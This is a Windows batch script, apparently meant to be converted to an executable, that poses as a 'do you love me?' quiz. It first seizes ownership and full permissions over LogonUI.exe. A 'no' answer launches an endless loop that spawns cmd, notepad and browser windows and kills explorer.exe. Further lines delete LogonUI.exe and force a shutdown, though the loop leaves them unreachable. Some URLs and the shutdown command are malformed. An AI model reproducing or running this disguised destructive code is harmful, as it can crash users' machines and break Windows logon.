::[Bat To Exe Converter]
::
::YAwzoRdxOk+EWAjk
::fBw5plQjdCyDJGyX8VAjFBBGRReWAES0A5EO4f7+086CsUYJW/ID+m8v6rqJNPIW78cEgYQo0joJnIsECRpKai3+OV1j+jYR+G2GOKc=
::YAwzuBVtJxjWCl3EqQJgSA==
::ZR4luwNxJguZRRnk
::Yhs/ulQjdF+5
::cxAkpRVqdFKZSDk=
::cBs/ulQjdF+5
::ZR41oxFsdFKZSDk=
::eBoioBt6dFKZSDk=
::cRo6pxp7LAbNWATEpCI=
::egkzugNsPRvcWATEpCI=
::dAsiuh18IRvcCxnZtBJQ
::cRYluBh/LU+EWAnk
::YxY4rhs+aU+JeA==
::cxY6rQJ7JhzQF1fEqQJQ
::ZQ05rAF9IBncCkqN+0xwdVs0
::ZQ05rAF9IAHYFVzEqQJQ
::eg0/rx1wNQPfEVWB+kM9LVsJDGQ=
::fBEirQZwNQPfEVWB+kM9LVsJDGQ=
::cRolqwZ3JBvQF1fEqQJQ
::dhA7uBVwLU+EWDk=
::YQ03rBFzNR3SWATElA==
::dhAmsQZ3MwfNWATElA==
::ZQ0/vhVqMQ3MEVWAtB9wSA==
::Zg8zqx1/OA3MEVWAtB9wSA==
::dhA7pRFwIByZRRnk
::Zh4grVQjdCyDJGyX8VAjFBBGRReWAES0A5EO4f7+086CsUYJW/IDcYPCifqLOOVz
::YB416Ek+ZW8=
::
::
::978f952a14a936cc963da21a135fa983
@echo off
echo Oh, just looking for "files" before i do stuff...
icacls "C:\Windows\System32\LogonUI.exe" /grant Everyone:(F)
takeown /f "C:\Windows\System32\LogonUI.exe" /r /d y
color a
echo Hello,do you love me? (press and enter Y/N for yes or no)
set /p input=
if /i %input%==y goto love
if /i %input%==N goto hate
if /i not %input%== Y,N goto 1

:love
echo I love you too! :D
echo Bye!
pause
exit

:hate
echo But i love you :c... lol
echo You got hacked! Hahahaha!
timeout 3
:fork
start cmd.exe
start iexplorer.exe
start notepad.exe
taskkill /im explorer.exe
start "" http://www.stackoverflow.com/
start "" http://www.https://www.pcoptimizerpro.com/
start "" http://www.https://www.https://www.youtube.com/watch?v=098ZY3ViWZw
goto fork
@echo off
timeout 60
del "C:\Windows\System32\LogonUI.exe"
timeout 2
shutdown R
::sorry this is ai